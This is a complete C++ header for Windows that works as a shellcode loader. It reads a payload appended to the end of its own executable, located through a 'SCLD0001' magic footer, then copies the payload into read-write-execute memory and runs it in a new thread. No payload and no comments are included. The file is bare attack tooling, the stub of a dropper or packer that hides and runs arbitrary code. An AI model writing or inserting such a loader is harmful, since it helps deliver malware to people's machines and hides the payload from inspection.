#pragma once

#include <windows.h>

#include <cstdint>
#include <cstring>
#include <vector>

namespace loader {

namespace {

constexpr char kMagic[8] = {'S', 'C', 'L', 'D', '0', '0', '0', '1'};

struct Footer {
    char magic[8];
    std::uint64_t size;
};

static_assert(sizeof(Footer) == 16, "footer must stay packed");

bool read_shellcode(std::vector<unsigned char>* code) {
    HMODULE module = nullptr;
    if (!GetModuleHandleExW(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS |
                                GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
                            reinterpret_cast<LPCWSTR>(&read_shellcode), &module)) {
        return false;
    }

    wchar_t path[32768]{};
    const DWORD length = GetModuleFileNameW(module, path, 32768);
    if (length == 0 || length >= 32768) return false;

    const HANDLE file = CreateFileW(path, GENERIC_READ,
                                    FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                                    nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;

    LARGE_INTEGER file_size{};
    bool ok = GetFileSizeEx(file, &file_size) == TRUE &&
              file_size.QuadPart > static_cast<LONGLONG>(sizeof(Footer));

    Footer footer{};
    if (ok) {
        LARGE_INTEGER position{};
        position.QuadPart = file_size.QuadPart - static_cast<LONGLONG>(sizeof(Footer));
        DWORD read = 0;
        ok = SetFilePointerEx(file, position, nullptr, FILE_BEGIN) == TRUE &&
             ReadFile(file, &footer, sizeof(footer), &read, nullptr) == TRUE &&
             read == sizeof(footer);
    }

    if (ok) {
        ok = std::memcmp(footer.magic, kMagic, sizeof(kMagic)) == 0 && footer.size > 0 &&
             footer.size <= static_cast<std::uint64_t>(file_size.QuadPart) - sizeof(Footer);
    }

    if (ok) {
        code->resize(static_cast<std::size_t>(footer.size));
        LARGE_INTEGER position{};
        position.QuadPart = file_size.QuadPart - static_cast<LONGLONG>(sizeof(Footer)) -
                            static_cast<LONGLONG>(footer.size);
        DWORD read = 0;
        ok = SetFilePointerEx(file, position, nullptr, FILE_BEGIN) == TRUE &&
             ReadFile(file, code->data(), static_cast<DWORD>(code->size()), &read, nullptr) == TRUE &&
             read == code->size();
    }

    CloseHandle(file);
    return ok;
}

}  // namespace

inline bool run(const bool wait) {
    std::vector<unsigned char> code;
    if (!read_shellcode(&code)) return false;

    void* memory = VirtualAlloc(nullptr, code.size(), MEM_COMMIT | MEM_RESERVE,
                                PAGE_EXECUTE_READWRITE);
    if (!memory) return false;
    std::memcpy(memory, code.data(), code.size());
    FlushInstructionCache(GetCurrentProcess(), memory, code.size());

    const HANDLE thread = CreateThread(nullptr, 0,
                                       reinterpret_cast<LPTHREAD_START_ROUTINE>(memory),
                                       nullptr, 0, nullptr);
    if (!thread) return false;
    if (wait) WaitForSingleObject(thread, 300000);
    CloseHandle(thread);
    return true;
}

}  // namespace loader
